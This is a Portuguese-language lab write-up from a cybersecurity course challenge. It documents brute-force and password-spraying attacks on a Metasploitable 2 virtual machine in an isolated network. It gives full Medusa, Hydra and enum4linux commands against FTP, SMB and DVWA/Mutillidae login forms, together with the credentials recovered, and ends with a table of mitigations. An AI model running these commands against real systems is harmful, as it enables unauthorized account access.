# 🛡️ Simulação de Ataques de Força Bruta e Medidas de Prevenção com Medusa e Hydra

Projeto prático desenvolvido para o desafio de cibersegurança da **DIO (Digital Innovation One)**, com o objetivo de simular ataques de força bruta e *password spraying* em um ambiente controlado, documentar os desafios técnicos encontrados e propor medidas eficazes de defesa e mitigação.

---

## 🖥️ Ambiente de Laboratório

Todos os testes foram executados em uma rede isolada (**Host-Only**) utilizando o **Oracle VirtualBox**, garantindo segurança e ausência de impacto em redes externas:

* **Máquina Atacante:** Kali Linux (`2026.3`)
* **Máquina Alvo (Vulnerável):** Metasploitable 2 (`IP: 192.168.56.101`)
* **Ferramentas Utilizadas:** `Medusa v2.3`, `Hydra v9.7`, `enum4linux`

---

## 📂 Preparação das Wordlists

Foram criadas duas *wordlists* personalizadas (`usuarios.txt` e `senhas.txt`) contendo credenciais comuns e padrões conhecidos para simular cenários reais de senhas fracas:

```bash
echo -e "msfadmin\nuser\nadmin\nservice\npostgres" > usuarios.txt
echo -e "123456\npassword\nmsfadmin\nadmin\n12345" > senhas.txt
```

---

## 🚀 Cenários Explorados

### 1. Força Bruta no Serviço FTP
Ataque automatizado contra o serviço de transferência de arquivos na porta 21 utilizando o módulo `ftp` do Medusa.

* **Comando executado:**
```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp -t 4
```
* **Resultado obtido:** Credencial comprometida com sucesso (`User: msfadmin` / `Password: msfadmin`).

![Resultado Ataque FTP](images/ftp.png)

---

### 2. Enumeração e Password Spraying no SMB
Primeiro foi realizada a enumeração de usuários válidos expostos no protocolo SMB com o `enum4linux` e, em seguida, um ataque de *password spraying* com o Medusa (testando uma única senha comum contra múltiplos usuários para evitar bloqueio de contas).

* **Comandos executados:**
```bash
# Enumeração de usuários
enum4linux -U 192.168.56.101

# Password Spraying
medusa -h 192.168.56.101 -U usuarios.txt -p "msfadmin" -M smbnt
```
* **Resultado obtido:** Acesso administrativo obtido no compartilhamento (`User: msfadmin` / `Password: msfadmin` - `ADMIN$ - Access Allowed`).

![Resultado Ataque SMB](images/smb.png)

---

### 3. Automação de Login em Aplicação Web (Troubleshooting e Exploração)

#### Etapa A: Comportamento do Medusa (`web-form`)
Ao apontar o módulo `web-form` do Medusa v2.3 diretamente para `/dvwa/login.php`, o servidor respondeu com redirecionamento **HTTP 302**, impedindo a leitura direta da resposta pelo módulo:

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M web-form -m FORM:"/dvwa/login.php" -m DENY-SIGNAL:"Login failed" -m FORM-DATA:"post?username=&password=&Login=Login"
```

![Erro 302 no Medusa](images/erro-302-dvwa.png)

Em seguida, o módulo `web-form` do Medusa foi validado com sucesso na execução das requisições POST contra a aplicação **Mutillidae** no mesmo servidor:

```bash
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M web-form -m FORM:"/mutillidae/index.php?page=login.php" -m DENY-SIGNAL:"Authentication Error" -m FORM-DATA:"post?username=&password=&login-php-submit-button=Login"
```

![Execução Web Form Medusa](images/web-mutillidae.png)

#### Etapa B: Adaptação com Hydra no DVWA
Para concluir a exploração do formulário de login do **DVWA** lidando nativamente com o redirecionamento HTTP 302 (conforme previsto nas diretrizes do desafio para adaptação com ferramentas equivalentes), foi utilizado o **Hydra**:

* **Comando executado:**
```bash
hydra -L usuarios.txt -P senhas.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```
* **Resultado obtido:** Credencial válida identificada (`login: admin` / `password: password`).

![Sucesso Web DVWA com Hydra](images/dvwa-hydra.png)

---

## 🛡️ Recomendações de Mitigação e Defesa

| Serviço / Vetor | Vulnerabilidade Explorada | Medidas de Prevenção Recomendadas |
| :--- | :--- | :--- |
| **FTP** | Transmissão em texto claro, credenciais padrão/fracas e ausência de limite de tentativas. | Migrar para **SFTP** ou **FTPS** (criptografados), remover contas padrão, exigir senhas complexas e implementar bloqueio automático por IP (ex: **Fail2Ban**). |
| **SMB** | Enumeração anônima (*Null Sessions*) e reutilização de senhas fracas. | Desabilitar sessões anônimas no `smb.conf`, bloquear portas SMB (`139` e `445`) no firewall para redes não confiáveis e aplicar políticas de bloqueio após falhas de login. |
| **Aplicação Web** | Falta de controle de taxa de requisições (*Rate Limiting*) e ausência de verificação humana. | Implementar **Rate Limiting**, bloqueio temporário progressivo de conta, **CAPTCHA** após tentativas falhas e **MFA (Autenticação Multifator)**. |

---

## ⚠️ Aviso Legal
Este projeto tem finalidade estritamente educacional. Todas as técnicas foram aplicadas exclusivamente em ambiente virtualizado local e isolado.


